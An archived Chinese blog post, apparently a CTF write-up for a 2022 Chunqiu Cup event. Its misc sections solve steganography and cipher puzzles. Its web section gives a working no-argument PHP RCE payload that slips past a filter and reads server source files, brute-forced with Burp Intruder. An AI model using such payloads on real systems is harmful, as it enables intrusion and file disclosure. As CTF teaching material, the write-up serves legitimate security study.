---
title: 春秋杯秋季赛2022-5-7 WP
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/139
published_at: '2022-05-07'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Hugo
- FixIt
- Writeup
summary: misc 签到关注“春秋伽玛”公众号，回复“上课铃声” 得到乐谱 在环境里面按出来就行 tiger按照提示 把png-key.txt里面的值rot47得到key 1 28a217fe 然后用cloack pixel解带密码的lsb隐写
  1 python lsb.py extract key.png-stego.png...
license: 版权归原作者所有
content_hash: sha256:f48ee533e19f837e88d54b2972ac4d8009868c5230b86bf81b4891bfad4b2e70
---

> **原文标题**：春秋杯秋季赛2022-5-7 WP
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/139>
> **发布日期**：2022-05-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-29，文中内容可能已过时。

## misc

### 签到

关注“春秋伽玛”公众号，回复“上课铃声”

得到乐谱

在环境里面按出来就行

### tiger

按照提示 把png-key.txt里面的值rot47得到key

```
28a217fe
```

然后用cloack pixel解带密码的lsb隐写

```
python lsb.py extract key.png-stego.png output.txt 28a217fe
```

打开txt 得到压缩包密码

```
71zr9H6jnXRHn64WBxMbCzz16saCZWiw
```

解压得到

[![image-20220507130927864](./images/01.webp)](https://file.shenghuo2.top/typecho/202205071309973.png?size=large)

key里面文件和flag里面的information一样 用明文爆破

得到密码

得到一个二维码

扫码得到的数据解零宽隐写 因为有u+200F 要用这个网址

<https://yuanfux.github.io/zero-width-web/>

```
Owl wvn n xhkm SBWav krttqbu gfq gja jhheu up yljycxjpu, vvtx R jzeh pydv usd zp lalhmk, ic brtkac ya whep{866q3755-t358-5119-txnr-juw666e8099m}, uroa okv!
```

再爆破维吉尼亚

<https://www.guballa.de/vigenere-solver>

```
You are a good CTFer because you can solve my challenge, next I will give you my secret, my secret is flag{866d3755-c358-5119-abeb-bda666a8099d}, have fun!
```

## web

### **Mercy-code**

[![image-20220507215410401](./images/02.webp)](https://file.shenghuo2.top/typecho/202205072154466.png?size=large)

一个过滤很多的无参rce

一般都是条件竞争

```gdscript3
cmd=var_dump(show_source(pos(array_reverse(scandir(chr(ord(hebrev(crypt(time())))))))));
```

intruder爆破就行

看返回结果length为2772的就是flag

[![image-20220507215701689](./images/03.webp)](https://file.shenghuo2.top/typecho/202205072157725.png?size=large)
